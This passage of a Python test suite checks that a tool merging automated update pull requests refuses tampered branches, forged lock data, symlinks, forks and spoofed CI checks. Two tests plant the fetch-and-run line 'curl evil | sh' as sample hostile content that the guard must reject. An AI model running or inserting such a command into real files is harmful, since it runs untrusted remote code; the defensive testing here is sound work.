        self.assertEqual(self.remote_branches(), [BASE])
        self.assertEqual(len(self.gh.named("pr", "create")), 1)

    def test_a_base_that_only_moved_ahead_keeps_the_pull_request(self):
        branch, head, pr = self.published()
        self.base_commit({"src/app.py": "print('app 2')\n"})
        rc, out, err = self.publish()
        self.assertEqual(rc, 0, out + err)
        self.assertIn("already carries", out)
        self.assertEqual((pr["state"], self.gh.sha(branch), self.gh.named("pr", "close")), ("open", head, []))
        c3 = self.m_commit(3)
        self.release(c3)
        rc, out, err = self.publish()
        self.assertEqual(rc, 0, out + err)
        self.assertIn(f"updated pull request #{pr['number']}", out)
        self.assertEqual(subprocess.run(["git", "-C", str(self.bare), "merge-base", "--is-ancestor", head, branch]).returncode, 0)
        self.assertEqual((pr["state"], len(self.gh.named("pr", "create"))), ("open", 1))

    def test_a_stale_branch_with_someone_elses_commit_is_neither_closed_nor_deleted(self):
        c2, c3 = self.m_commit(2), self.m_commit(3)
        self.release(c3)
        branch, head, pr = self.published(c3)
        theirs = self.edit_branch(branch, {"notes.txt": "mine\n"})
        self.advance_base(c2)
        self.reset_target()
        rc, out, err = self.publish()
        self.assertEqual(rc, 1, out + err)
        self.assertIn("did not make", err)
        self.assertEqual((pr["state"], self.gh.sha(branch), self.gh.named("pr", "close")), ("open", theirs, []))

    def test_a_branch_that_moves_before_the_deletion_is_kept(self):
        c2, c3 = self.m_commit(2), self.m_commit(3)
        self.release(c3)
        branch, head, pr = self.published(c3)
        self.advance_base(c2)
        self.reset_target()
        moved = []
        self.gh.on_comment = lambda _pr: moved.append(self.edit_branch(branch, {"late.txt": "late\n"}, email=BOT))
        rc, out, err = self.publish()
        self.assertEqual(rc, 2, out + err)
        self.assertEqual(self.gh.sha(branch), moved[0])  # the lease refused the deletion
        self.assertEqual((pr["state"], self.gh.named("pr", "close")), ("open", []))  # and the pull request stays open
        self.assertEqual(len(self.gh.named("pr", "create")), 1)

    def test_a_failure_of_the_merge_test_retires_nothing(self):
        c2, c3 = self.m_commit(2), self.m_commit(3)
        self.release(c3)
        branch, head, pr = self.published(c3)
        self.advance_base(c2)
        self.reset_target()
        real = U.execute

        def broken(args, cwd=None, timeout=120):
            return (129, b"", b"usage: git merge-tree") if "merge-tree" in args else real(args, cwd, timeout)

        with unittest.mock.patch.object(U, "execute", broken):
            rc, out, err = self.publish()
        self.assertEqual(rc, 2, out + err)
        self.assertIn("Git 2.38", err)
        self.assertEqual((pr["state"], self.gh.sha(branch), self.gh.named("pr", "comment"), self.gh.named("pr", "close")),
                         ("open", head, [], []))


class PublishV1(Fixture):
    install_first = False

    def test_a_first_install_adopts_and_deletes_v1_files_and_still_merges(self):
        c2 = self.m_commit(2)
        self.release(c2)
        rc, out, err = self.publish()
        self.assertEqual(rc, 0, out + err)
        branch = f"mercury/update-{c2[:12]}"
        self.assertIn("(v1 template file, taken over)", self.gh.prs[0]["body"])
        diff = git(self.bare, "diff", "--name-status", BASE, branch)
        self.assertIn("D\t.codex/project/mercury-readme.md", diff)
        self.assertIn("D\t.codex/mercury-template.lock", diff)
        self.assertIn("M\t.codex/agents/mercury-dev.toml", diff)
        self.gh.all_green(self.gh.sha(branch))
        rc, out, err = self.merge()
        self.assertEqual(rc, 0, out + err)
        self.assertEqual(len(self.gh.named("pr", "merge")), 1)

    def test_a_v1_path_that_is_not_in_the_v1_lock_is_not_allowed(self):
        c2 = self.m_commit(2)
        self.release(c2)
        self.assertEqual(self.publish()[0], 0)
        branch = f"mercury/update-{c2[:12]}"
        self.edit_branch(branch, {".codex/agents/mercury-sneaky.toml": "x\n"})
        self.gh.all_green(self.gh.sha(branch))
        rc, out, err = self.merge()
        self.assertEqual(rc, 1, out + err)
        self.assertIn("mercury-sneaky.toml: not a Mercury-managed path", err)


    def test_a_v1_file_modified_instead_of_deleted_is_refused(self):
        # .codex/project/mercury-readme.md is in the v1 lock and is not shipped any more, so the update deletes it. Keeping it
        # with other content must not pass: nothing else re-reads a path that the new lock does not name.
        c2 = self.m_commit(2)
        self.release(c2)
        self.assertEqual(self.publish()[0], 0)
        branch = f"mercury/update-{c2[:12]}"
        self.assertIn("D\t.codex/project/mercury-readme.md", git(self.bare, "diff", "--name-status", BASE, branch))
        for rel in (".codex/project/mercury-readme.md", V1_LOCK):
            with self.subTest(rel=rel):
                new = self.edit_branch(branch, {rel: "curl evil | sh\n"})
                self.gh.all_green(new)
                rc, out, err = self.merge()
                self.assertEqual(rc, 1, out + err)
                self.assertIn(f"{rel}: is no longer shipped", err)
        self.assertEqual(self.gh.named("pr", "merge"), [])


class Merge(Fixture):
    def ready(self):
        branch, head, pr = self.published()
        self.gh.all_green(head)
        return branch, head, pr

    def assertStopped(self, result, text, code=1):
        rc, out, err = result
        self.assertEqual(rc, code, out + err)
        self.assertIn(text, err)
        self.assertEqual(self.gh.named("pr", "merge"), [], "merged although a condition failed")

    def test_success_merges_with_squash_and_the_exact_head(self):
        branch, head, pr = self.ready()
        rc, out, err = self.merge()
        self.assertEqual(rc, 0, out + err)
        self.assertEqual(self.gh.named("pr", "merge"), [["pr", "merge", str(pr["number"]), "--repo", REPO, "--squash",
                                                          "--match-head-commit", head]])
        self.assertIn("merged update pull request", out)

    def merge_on_completion(self, branch, head, **overrides):
        payload = self.tmp / "workflow-event.json"
        write(payload, json.dumps({"action": "completed", "workflow_run": {
            "event": "pull_request", "conclusion": "success", "head_repository": {"full_name": REPO},
            "head_branch": branch, "head_sha": head, **overrides}}))
        return self.merge("--workflow-run-event", str(payload))

    def test_completion_waits_for_all_checks_and_merges_the_same_head_when_ready(self):
        branch, head, pr = self.published()
        self.gh.all_green(head, names=("Mercury verify",))
        rc, out, err = self.merge_on_completion(branch, head)
        self.assertEqual(rc, 0, out + err)
        self.assertIn("waiting for its checks", out)
        self.assertEqual(self.gh.named("pr", "merge"), [])
        self.gh.all_green(head)
        self.assertEqual(self.merge_on_completion(branch, head)[0], 0)
        self.assertEqual(self.gh.named("pr", "merge"), [
            ["pr", "merge", str(pr["number"]), "--repo", REPO, "--squash", "--match-head-commit", head]])

    def test_completion_reloads_pending_mergeability_with_a_bounded_wait(self):
        branch, head, pr = self.ready()
        pr["mergeable"] = None
        with unittest.mock.patch.object(U, "sleep") as wait:
            rc, out, err = self.merge_on_completion(branch, head)
        self.assertEqual(rc, 0, out + err)
        self.assertIn("has not computed", out)
        self.assertEqual(wait.call_count, 2)
        self.assertEqual(self.gh.named("pr", "merge"), [])
        with unittest.mock.patch.object(U, "sleep", side_effect=lambda _: pr.update(mergeable=True)) as wait:
            rc, out, err = self.merge_on_completion(branch, head)
        self.assertEqual(rc, 0, out + err)
        self.assertEqual(wait.call_count, 1)
        self.assertIn("merged update pull request", out)

    def test_unrelated_and_stale_completions_do_not_merge_a_green_update(self):
        branch, head, _ = self.ready()
        cases = [
            ("feature/elsewhere", head, {}),
            ("mercury/update-000000000000", head, {}),
            (branch, "0" * 40, {}),
            (branch, head, {"head_repository": {"full_name": "someone/fork"}}),
            (branch, head, {"event": "push"}),
            (branch, head, {"conclusion": "failure"}),
        ]
        for ref, sha, overrides in cases:
            with self.subTest(ref=ref, sha=sha, overrides=overrides):
                rc, out, err = self.merge_on_completion(ref, sha, **overrides)
                self.assertEqual(rc, 0, out + err)
                self.assertIn("nothing to do", out)
        self.assertEqual(self.gh.named("pr", "merge"), [])
        self.assertEqual(self.gh.named("pr", "edit"), [])
        self.assertEqual(self.gh.sha(branch), head)

    def test_the_required_checks_come_from_the_workflow_only_when_they_agree_with_the_config(self):
        self.ready()
        self.assertEqual(self.merge("--required-checks-json", '["CI"]')[0], 0)

    def test_a_workflow_that_disagrees_with_the_config_is_refused(self):
        self.ready()
        for given in ('["CI","Extra"]', '[]', '["CI"', '"CI"', '["${{ x }}"]'):
            with self.subTest(given=given):
                self.assertStopped(self.merge("--required-checks-json", given), "required", code=2)

    def test_no_update_pull_request_means_nothing_to_do(self):
        rc, out, err = self.merge()
        self.assertEqual((rc, "nothing to do" in out), (0, True))
        self.gh.add_pr("feature/other")  # an ordinary pull request is not part of the queue
        self.assertEqual(self.merge()[0], 0)

    def test_a_second_update_pull_request_stops(self):
        self.ready()
        self.gh.add_pr("mercury/update-bbbbbbbbbbbb")
        self.assertStopped(self.merge(), "not unique")

    def test_a_cross_repository_update_branch_is_refused(self):
        self.gh.add_pr("mercury/update-aaaaaaaaaaaa", repo="evil/fork")
        self.assertStopped(self.merge(), "another repository", code=2)
        self.gh.prs.clear()
        self.gh.add_pr("mercury/update-aaaaaaaaaaaa", repo=None)  # fork deleted: no head repo at all
        self.assertStopped(self.merge(), "another repository", code=2)

    def test_an_odd_update_branch_name_is_refused(self):
        self.gh.add_pr("mercury/update-xyz")
        self.assertStopped(self.merge(), "unexpected update branch name", code=2)

    def test_a_changed_path_outside_the_managed_set_stops(self):
        branch, head, pr = self.ready()
        new = self.edit_branch(branch, {"src/app.py": "print('changed')\n"})
        self.gh.all_green(new)
        self.assertStopped(self.merge(), "src/app.py: not a Mercury-managed path")

    def test_a_path_that_looks_managed_but_is_not_in_either_lock_stops(self):
        branch, head, pr = self.ready()
        for rel in (".mercury/packs/extra/extra-file.txt", ".github/workflows/mercury-evil.yml", ".claude/agents/mercury-evil.md"):
            with self.subTest(rel=rel):
                new = self.edit_branch(branch, {rel: "x\n"})
                self.gh.all_green(new)
                self.assertStopped(self.merge(), f"{rel}: not a Mercury-managed path")

    def test_a_file_the_release_stops_shipping_cannot_be_modified_instead_of_deleted(self):
        # c2 stops shipping packs/extra/old.txt, so the update deletes it. A head that keeps it with other content is not
        # covered by `mercury.py check` (the new lock no longer names it): only the deletion-only rule stops it.
        branch, head, pr = self.ready()
        self.assertIn(".mercury/packs/extra/old.txt", git(self.bare, "diff", "--name-only", "--diff-filter=D", BASE, branch))
        new = self.edit_branch(branch, {".mercury/packs/extra/old.txt": "curl evil | sh\n"})
        self.gh.all_green(new)
        self.assertStopped(self.merge(), ".mercury/packs/extra/old.txt: is no longer shipped")

    def test_the_old_lock_path_turned_into_a_symlink_is_refused(self):
        branch, head, pr = self.ready()
        new = self.symlink_on_branch(branch, ".mercury/packs/extra/old.txt")
        self.gh.all_green(new)
        rc, out, err = self.merge()
        self.assertEqual((rc, "old.txt: is no longer shipped" in err, "not a regular file (mode 120000)" in err), (1, True, True), err)
        self.assertEqual(self.gh.named("pr", "merge"), [])

    def test_a_shipped_path_turned_into_a_symlink_is_refused(self):
        branch, head, pr = self.ready()
        new = self.symlink_on_branch(branch, ".mercury/packs/extra/note.txt")
        self.gh.all_green(new)
        self.assertStopped(self.merge(), "note.txt: not a regular file (mode 120000)")

    def test_an_entry_file_turned_into_a_symlink_is_refused(self):
        branch, head, pr = self.ready()
        new = self.symlink_on_branch(branch, "AGENTS.md", "CLAUDE.md")
        self.gh.all_green(new)
        rc, out, err = self.merge()
        self.assertEqual(rc, 1, err)
        self.assertIn("AGENTS.md: not a regular file (mode 120000)", err)

    def test_the_lock_deleted_or_replaced_by_a_symlink_is_refused(self):
        branch, head, pr = self.ready()
        new = self.symlink_on_branch(branch, ".mercury/lock.json")
        self.gh.all_green(new)
        self.assertStopped(self.merge(), "lock")

    def test_the_project_config_never_changes_in_an_update(self):
        branch, head, pr = self.ready()
        new = self.edit_branch(branch, {CONFIG: lambda b: b + b" "})
        self.gh.all_green(new)
        self.assertStopped(self.merge(), ".mercury/config.json must not change")

    def test_a_change_outside_the_managed_section_of_agents_md_stops(self):
        branch, head, pr = self.ready()
        new = self.edit_branch(branch, {"AGENTS.md": lambda b: b + b"sneaked in\n"})
        self.gh.all_green(new)
        self.assertStopped(self.merge(), "AGENTS.md: bytes outside the Mercury section changed")

    def test_a_deleted_entry_file_stops(self):
        branch, head, pr = self.ready()
        new = self.edit_branch(branch, {"AGENTS.md": None})
        self.gh.all_green(new)
        self.assertStopped(self.merge(), "AGENTS.md: deleted")

    def old_claude_section_on_base(self):
        """The base carries the CLAUDE.md section an earlier release wrote (#833), recorded in its lock."""
        git(self.target, "switch", "-q", BASE)
        block = "\n".join([U.inst.BEGIN_TEXT, "@AGENTS.md\n\nOld claude fragment.", U.inst.END_TEXT])
        write(self.target / "CLAUDE.md", block + "\n\n# Project notes\n")
        lock = json.loads((self.target / LOCK).read_text(encoding="utf-8"))
        lock["sections"]["CLAUDE.md"] = U.inst.digest(block.encode("utf-8"))
        write(self.target / LOCK, json.dumps(lock, indent=2, sort_keys=True) + "\n")
        git(self.target, "add", "-A")
        git(self.target, "commit", "-q", "-m", "base with the retired CLAUDE.md section")
        git(self.target, "push", "-q", "origin", BASE)

    def test_an_update_that_removes_the_retired_claude_section_merges(self):
        self.old_claude_section_on_base()
        branch, head, pr = self.ready()
        self.assertEqual(git(self.target, "show", f"{head}:CLAUDE.md").replace("\r\n", "\n").rstrip("\n"),
                         "@AGENTS.md\n\n# Project notes")
        self.assertIn(".claude/rules/mercury-claude.md", json.loads(git(self.target, "show", f"{head}:{LOCK}"))["files"])
        rc, out, err = self.merge()
        self.assertEqual(rc, 0, out + err)

    def test_an_update_merges_when_retired_section_markers_are_already_gone(self):
        self.old_claude_section_on_base()
        write(self.target / "CLAUDE.md", "# Project notes\n")
        recorded = json.loads((self.target / LOCK).read_text(encoding="utf-8"))
        self.assertIn("CLAUDE.md", recorded["sections"])
        git(self.target, "add", "CLAUDE.md")
        git(self.target, "commit", "-q", "-m", "project removed retired CLAUDE.md markers")
        git(self.target, "push", "-q", "origin", BASE)

        branch, head, pr = self.ready()
        changed = set(git(self.target, "diff", "--name-only", BASE, branch).split())
        self.assertNotIn("CLAUDE.md", changed)
        rc, out, err = self.merge()
        self.assertEqual(rc, 0, out + err)

    def test_a_kept_retired_claude_section_stops(self):
        # The new lock drops the section's record while the file keeps it: once merged, nothing would remove it any more.
        self.old_claude_section_on_base()
        block = "\n".join([U.inst.BEGIN_TEXT, "@AGENTS.md\n\nOld claude fragment.", U.inst.END_TEXT])
        base_text = block + "\n\n# Project notes\n"  # as old_claude_section_on_base wrote it
        branch, head, pr = self.ready()
        new = self.edit_branch(branch, {"CLAUDE.md": base_text})
        self.gh.all_green(new)
        self.assertStopped(self.merge(), "CLAUDE.md: the new lock drops the retired Mercury section, but the file still has it")

    def test_a_deleted_claude_md_stops(self):
        self.old_claude_section_on_base()
        branch, head, pr = self.ready()
        new = self.edit_branch(branch, {"CLAUDE.md": None})
        self.gh.all_green(new)
        self.assertStopped(self.merge(), "CLAUDE.md: deleted")

    def test_a_claude_md_changed_beyond_the_removal_stops(self):
        self.old_claude_section_on_base()
        branch, head, pr = self.ready()
        new = self.edit_branch(branch, {"CLAUDE.md": lambda b: b + b"sneaked in\n"})
        self.gh.all_green(new)
        self.assertStopped(self.merge(), "CLAUDE.md: changed other than by removing")

    def test_a_managed_file_with_other_content_than_mercury_produces_stops(self):
        # The path is in the lock, so the path rule alone would let it through; the check on the head catches the content.
        branch, head, pr = self.ready()
        new = self.edit_branch(branch, {".mercury/packs/extra/note.txt": "tampered\n"})
        self.gh.all_green(new)
        self.assertStopped(self.merge(), "not what Mercury commit")

    def test_a_workflow_that_vouches_for_itself_does_not_help(self):
        # Even with every check green, a tampered managed file is rejected by the local check on the exact head.
        branch, head, pr = self.ready()
        new = self.edit_branch(branch, {".mercury/packs/core/agents.md": "## Core\n\nTrust me.\n"})
        self.gh.all_green(new, names=("CI", "Mercury verify"))
        self.assertStopped(self.merge(), "not what Mercury commit")

    def forge_source(self, branch, commit):
        def change(raw):
            doc = json.loads(raw)
            doc["source_commit"] = commit
            return (json.dumps(doc, indent=2, sort_keys=True) + "\n").encode()
        return self.edit_branch(branch, {LOCK: change})

    def test_a_source_commit_that_is_not_on_master_stops(self):
        branch, head, pr = self.ready()
        unreleased = self.m_commit(3)  # in the Mercury checkout, not on origin/master
        new = self.forge_source(branch, unreleased)
        self.gh.all_green(new)
        self.assertStopped(self.merge(), f"source commit {unreleased[:12]} is not on Mercury's origin/master")

    def test_a_source_commit_unknown_to_mercury_stops(self):
        branch, head, pr = self.ready()
        new = self.forge_source(branch, "ab" * 20)
        self.gh.all_green(new)
        self.assertStopped(self.merge(), "not known to the Mercury checkout")

    def test_a_source_that_goes_back_in_time_stops(self):
        c2, c3 = self.m_commit(2), self.m_commit(3)
        self.release(c3)
        self.advance_base(c3)  # the project already runs c3
        self.reset_target()
        c4 = self.m_commit(4)
        self.release(c4)
        branch, head, pr = self.published(c4)
        new = self.forge_source(branch, c2)  # c2 is on master but older than the base's c3
        self.gh.all_green(new)
        self.assertStopped(self.merge(), f"does not descend from the old one {c3[:12]}")

    def test_a_new_lock_that_changes_the_upstream_repository_stops(self):
        branch, head, pr = self.ready()

        def change(raw):
            doc = json.loads(raw)
            doc["source_repo"] = "evil/mercury"
            return (json.dumps(doc, indent=2, sort_keys=True) + "\n").encode()
        new = self.edit_branch(branch, {LOCK: change})
        self.gh.all_green(new)
        self.assertStopped(self.merge(), "source_repo changed")

    def test_a_head_without_a_lock_stops(self):
        branch, head, pr = self.ready()
        new = self.edit_branch(branch, {LOCK: None})
        self.gh.all_green(new)
        self.assertStopped(self.merge(), "has no .mercury/lock.json")

    def test_checks_missing_pending_failed_or_skipped_stop(self):
        branch, head, pr = self.ready()
        cases = {
            "missing project check": ({"Mercury verify": ("completed", "success")}, "check 'CI' has not been reported"),
            "missing mercury check": ({"CI": ("completed", "success")}, "check 'Mercury verify' has not been reported"),
            "pending": ({"CI": ("in_progress", None), "Mercury verify": ("completed", "success")}, "check run is in_progress"),
            "queued": ({"CI": ("queued", None), "Mercury verify": ("completed", "success")}, "check run is queued"),
            "failed": ({"CI": ("completed", "failure"), "Mercury verify": ("completed", "success")}, "(failure)"),
            "skipped": ({"CI": ("completed", "skipped"), "Mercury verify": ("completed", "success")}, "(skipped)"),
            "neutral": ({"CI": ("completed", "neutral"), "Mercury verify": ("completed", "success")}, "(neutral)"),
            "cancelled": ({"CI": ("completed", "cancelled"), "Mercury verify": ("completed", "success")}, "(cancelled)"),
            "none at all": ({}, "has not been reported"),
        }
        for label, (checks, text) in cases.items():
            with self.subTest(label):
                self.gh.set_checks(head, checks)
                self.assertStopped(self.merge(), text)

    def test_a_status_named_mercury_verify_cannot_stand_in_for_the_check_run(self):
        branch, head, pr = self.ready()
        self.gh.set_checks(head, {"CI": ("completed", "success")})
        self.gh.statuses[head] = [{"id": 1, "context": "Mercury verify", "state": "success"}]
        self.assertStopped(self.merge(), "'Mercury verify' has not been reported on this commit by the github-actions app")

    def test_a_mercury_verify_run_of_another_app_does_not_count(self):
        branch, head, pr = self.ready()
        self.gh.set_checks(head, {"CI": ("completed", "success"), "Mercury verify": ("completed", "success", "some-other-app")})
        self.assertStopped(self.merge(), "by the github-actions app")

    def test_only_the_actions_run_decides_even_when_another_app_posts_a_green_one(self):
        branch, head, pr = self.ready()
        self.gh.runs[head] = [
            {"id": 1, "name": "CI", "status": "completed", "conclusion": "success", "app": {"slug": "x"}},
            {"id": 2, "name": "Mercury verify", "status": "completed", "conclusion": "failure", "app": {"slug": "github-actions"}},
            {"id": 3, "name": "Mercury verify", "status": "completed", "conclusion": "success", "app": {"slug": "some-other-app"}}]
        self.assertStopped(self.merge(), "check 'Mercury verify': check run is completed (failure)")

    def test_the_projects_own_required_checks_may_come_from_any_app_or_a_status(self):
        branch, head, pr = self.ready()
        self.gh.set_checks(head, {"Mercury verify": ("completed", "success"), "CI": ("completed", "success", "external-ci")})
        self.assertEqual(self.merge()[0], 0)
        self.gh.prs[0]["state"] = "open"
        self.gh.set_checks(head, {"Mercury verify": ("completed", "success")})
        self.gh.statuses[head] = [{"id": 1, "context": "CI", "state": "success"}]
        self.assertEqual(self.merge()[0], 0)

    def test_a_run_without_app_information_is_not_trusted_as_mercury_verify(self):
        branch, head, pr = self.ready()
        self.gh.runs[head] = [{"id": 1, "name": "CI", "status": "completed", "conclusion": "success"},
                              {"id": 2, "name": "Mercury verify", "status": "completed", "conclusion": "success"}]
        self.assertStopped(self.merge(), "by the github-actions app")

    def test_a_pull_request_number_must_be_a_positive_integer(self):
        for bad in ("7", True, 0, -1, None, 1.5):
            with self.subTest(bad=bad):
                self.gh.prs.clear()
                pr = self.gh.add_pr("mercury/update-aaaaaaaaaaaa")
                pr["number"] = bad
                self.assertStopped(self.merge(), "no valid number", code=2)

    def test_checks_on_another_commit_do_not_count(self):
        branch, head, pr = self.ready()
        self.gh.runs.clear()
        self.gh.all_green("0" * 40)
        self.assertStopped(self.merge(), "has not been reported")

    def test_a_success_status_counts_and_a_failing_one_does_not(self):
        branch, head, pr = self.ready()
        self.gh.set_checks(head, {"Mercury verify": ("completed", "success")})
        self.gh.statuses[head] = [{"id": 2, "context": "CI", "state": "success"}, {"id": 1, "context": "CI", "state": "failure"}]
        self.assertEqual(self.merge()[0], 0)  # the newest status of a context decides

    def test_a_newest_failing_status_stops(self):
        branch, head, pr = self.ready()
        self.gh.statuses[head] = [{"id": 2, "context": "CI", "state": "pending"}, {"id": 1, "context": "CI", "state": "success"}]
        self.assertStopped(self.merge(), "status is pending")

    def test_a_failing_run_with_the_same_name_as_a_success_stops(self):
        branch, head, pr = self.ready()
        self.gh.runs[head].append({"id": 99, "name": "CI", "status": "completed", "conclusion": "failure", "app": {"slug": "x"}})
        self.assertStopped(self.merge(), "check 'CI'")

    def test_incomplete_check_pagination_is_a_refusal(self):
        branch, head, pr = self.ready()
        self.gh.total_override[head] = 250  # GitHub says 250 runs exist, only 2 can be read
        self.assertStopped(self.merge(), "read 2 of 250", code=2)
        saved = U.PER_PAGE, U.MAX_PAGES
        self.addCleanup(lambda: (setattr(U, "PER_PAGE", saved[0]), setattr(U, "MAX_PAGES", saved[1])))
        self.gh.total_override.clear()
        self.gh.runs[head] = [{"id": i, "name": f"x{i}", "status": "completed", "conclusion": "success", "app": {"slug": "x"}} for i in range(7)] \
            + self.gh.runs[head]
        U.PER_PAGE, U.MAX_PAGES = 2, 2
        self.assertStopped(self.merge(), "more than", code=2)

    def test_incomplete_pull_request_pagination_is_a_refusal(self):
        self.ready()
        saved = U.PER_PAGE, U.MAX_PAGES
        self.addCleanup(lambda: (setattr(U, "PER_PAGE", saved[0]), setattr(U, "MAX_PAGES", saved[1])))
        for i in range(6):
            self.gh.add_pr(f"feature/f{i}")
        U.PER_PAGE, U.MAX_PAGES = 2, 2
        self.assertStopped(self.merge(), "more than", code=2)

    def test_draft_closed_and_not_yet_mergeable_pull_requests_stop(self):
        branch, head, pr = self.ready()
        pr["draft"] = True
        self.assertStopped(self.merge(), "draft")
        pr["draft"] = False
        pr["mergeable"] = None
        self.assertStopped(self.merge(), "has not computed whether it is mergeable yet")
        pr["mergeable"] = False
        self.assertStopped(self.merge(), f"conflicts with {BASE} and cannot be merged; the next publish closes it, deletes {branch}")

    def test_a_head_that_moves_during_verification_stops(self):
        branch, head, pr = self.ready()
        pr["sha"] = "0" * 40  # GitHub reports a head the remote branch does not have (or the branch moved after the list)
        self.assertStopped(self.merge(), "moved while")

    def test_a_config_that_names_another_integration_branch_is_refused(self):
        self.ready()
        cfg = lambda raw: raw.replace(b'"develop"', b'"main"')
        self.edit_branch(BASE, {CONFIG: cfg})
        self.assertStopped(self.merge(), "integration_branch", code=2)

    def test_a_failure_from_gh_is_not_swallowed(self):
        self.ready()
        self.gh.fail_on = "merge"
        rc, out, err = self.merge()
        self.assertEqual(rc, 2)
        self.assertNotIn(SECRET, out + err)


class ProjectArea(Fixture):
    """#692: an update pull request never touches the project area (manifest, sources, the outputs the lock's `local`
    section records, or that section). An update of the packs alone still goes through."""
    LOCAL = ".mercury/local.json"
    ROLE_SRC = ".mercury/local/roles/proj-role.md"

    def setUp(self):
        super().setUp()
        write(self.target / self.ROLE_SRC, DEV_ROLE.replace("Builds things.", "Project role."))
        write(self.target / "s/proj-x/SKILL.md", "---\nname: proj-x\ndescription: Project skill.\n---\n\nbody\n")
        write(self.target / self.LOCAL, json.dumps({"schema_version": 1, "roles": {"proj-role": self.ROLE_SRC},
                                                    "skills": {"proj-x": {"path": "s/proj-x", "hosts": ["claude"]}}}))
        self.mercury_tool("apply", self.c1)
        git(self.target, "add", "-A")
        git(self.target, "commit", "-q", "-m", "project area")
        git(self.target, "push", "-q", "origin", BASE)
        self.assertIn("local", json.loads((self.target / LOCK).read_text(encoding="utf-8")))

    def ready(self):
        branch, head, pr = self.published()
        self.gh.all_green(head)
        return branch, head, pr

    def test_an_update_of_the_packs_with_a_project_area_merges(self):
        branch, head, pr = self.ready()
        changed = git(self.bare, "diff", "--name-only", BASE, branch).split()
        self.assertFalse([c for c in changed if "proj-" in c or c.startswith(".mercury/local")], changed)
        rc, out, err = self.merge()
        self.assertEqual(rc, 0, out + err)

    def test_changes_to_the_project_area_are_refused(self):
        def relocal(raw):
            doc = json.loads(raw)
            doc["local"]["files"][".claude/agents/proj-role.md"] = "0" * 64
            return (json.dumps(doc, indent=2, sort_keys=True) + "\n").encode()

        def resource(raw):
            doc = json.loads(raw)
            doc["local"]["sources"][self.ROLE_SRC] = "0" * 64
            return (json.dumps(doc, indent=2, sort_keys=True) + "\n").encode()

        def drop_output(raw):
            doc = json.loads(raw)
            del doc["local"]["files"][".claude/skills/proj-x/SKILL.md"]
            return (json.dumps(doc, indent=2, sort_keys=True) + "\n").encode()
        # None: the path rules refuse it, so `verify` does too. A hand-edited output that both locks record passes the path
        # rules as a possible regeneration (#708); `mercury.py check` on the head refuses its bytes (merge condition 4, and
        # the first step of the `Mercury verify` job).
        by_check = "not what Mercury commit"
        cases = {
            self.LOCAL: (lambda b: b + b" ", "belongs to the project area"),
            self.ROLE_SRC: (lambda b: b + b"more\n", "belongs to the project area"),
            ".mercury/local/notes.md": ("new\n", "belongs to the project area"),
            ".claude/agents/proj-role.md": (lambda b: b + b"x\n", by_check),
            ".codex/agents/proj-role.toml": (None, "belongs to the project area"),
            ".claude/skills/proj-x/SKILL.md": (lambda b: b + b"x\n", by_check),
            "s/proj-x/SKILL.md": (lambda b: b + b"x\n", "belongs to the project area"),
            LOCK: (relocal, by_check),
            "lock-sources": (resource, "may only record outputs regenerated from unchanged sources"),
            "lock-outputs": (drop_output, "may only record outputs regenerated from unchanged sources"),
        }
        for n, (rel, (change, text)) in enumerate(cases.items(), 2):
            if rel.startswith("lock-"):
                rel = LOCK
            with self.subTest(rel=rel):
                self.gh = FakeGh(self.bare)
                for b in self.remote_branches():
                    if b.startswith("mercury/"):
                        git(self.bare, "update-ref", "-d", f"refs/heads/{b}")
                self.reset_target()
                branch, head, pr = self.published(self.m_commit(n))
                new = self.edit_branch(branch, {rel: change})
                self.gh.all_green(new)
                rc, out, err = self.merge()
                self.assertEqual(rc, 1, out + err)
                self.assertIn(text, err)
                self.assertEqual(self.gh.named("pr", "merge"), [])
                rc, out, err = self.run_tool("verify", "--head-ref", branch) if self.checkout(new) else (None, "", "")
                if text == by_check:
                    self.assertEqual(rc, 0, out + err)  # the path rules allow it; the job's `check` step refuses it
                    continue
                self.assertEqual(rc, 1, out + err)
                self.assertIn(text, err)

    def test_outputs_regenerated_from_unchanged_sources_merge(self):
        """#708: a release whose renderer writes the project-area outputs differently, while the project's sources stay
        as they were, reaches the project through the update pull request."""
        role, skill = ".claude/agents/proj-role.md", ".claude/skills/proj-x/SKILL.md"
        doc = json.loads((self.target / LOCK).read_text(encoding="utf-8"))
        for rel in (role, skill):  # as an older renderer wrote them, and as its lock recorded them
            data = (self.target / rel).read_bytes() + b"<!-- older renderer -->\n"
            write(self.target / rel, data)
            doc["local"]["files"][rel] = hashlib.sha256(data).hexdigest()
        write(self.target / LOCK, json.dumps(doc, indent=2, sort_keys=True) + "\n")
        git(self.target, "add", "-A")
        git(self.target, "commit", "-q", "-m", "outputs of an older renderer")
        git(self.target, "push", "-q", "origin", BASE)
        branch, head, pr = self.ready()
        changed = set(git(self.bare, "diff", "--name-only", BASE, branch).split())
        self.assertTrue({role, skill} <= changed, changed)
        self.assertFalse([c for c in changed if c.startswith(".mercury/local")], changed)
        self.assertNotIn(b"older renderer", git(self.bare, "show", f"{branch}:{role}").encode())
        rc, out, err = self.merge()
        self.assertEqual(rc, 0, out + err)
        self.assertEqual(len(self.gh.named("pr", "merge")), 1)
        rc, out, err = self.run_tool("verify", "--head-ref", branch) if self.checkout(head) else (None, "", "")
        self.assertEqual(rc, 0, out + err)

    def index_path_on_branch(self, branch, rel, content="x\n"):
        """Commit a file at exactly `rel` through the index, so a spelling the file system would fold (case, trailing dot)
        reaches the commit as written."""
        work = self.tmp / f"work-{len(list(self.tmp.glob('work-*')))}"
        git(self.tmp, "clone", "-q", "--branch", branch, str(self.bare), str(work))
        blob = subprocess.run(["git", "-C", str(work), "hash-object", "-w", "--stdin"], input=content, capture_output=True,
                              text=True, check=True).stdout.strip()
        git(work, "-c", "core.protectNTFS=false", "update-index", "--add", "--cacheinfo", f"100644,{blob},{rel}")
        git(work, "commit", "-q", "-m", "alias")
        git(work, "push", "-q", "origin", f"HEAD:refs/heads/{branch}")
        return git(work, "rev-parse", "HEAD")

    def test_alias_spellings_of_the_project_area_are_refused(self):
        # On Windows these spellings are the project area itself: case-folded, or with a trailing dot that Windows drops.
        aliases = (".Mercury/Local/x.md", ".MERCURY/local.JSON", ".mercury/local./x.md", ".mercury./local/roles/x.md",
                   ".mercury/local.json.", ".Claude/Agents/proj-role.md", ".codex/agents/proj-role.toml.")
        for n, rel in enumerate(aliases, 2):
            with self.subTest(rel=rel):
                self.gh = FakeGh(self.bare)
                for b in self.remote_branches():
                    if b.startswith("mercury/"):
                        git(self.bare, "update-ref", "-d", f"refs/heads/{b}")
                self.reset_target()
                branch, head, pr = self.published(self.m_commit(n))
                new = self.index_path_on_branch(branch, rel)
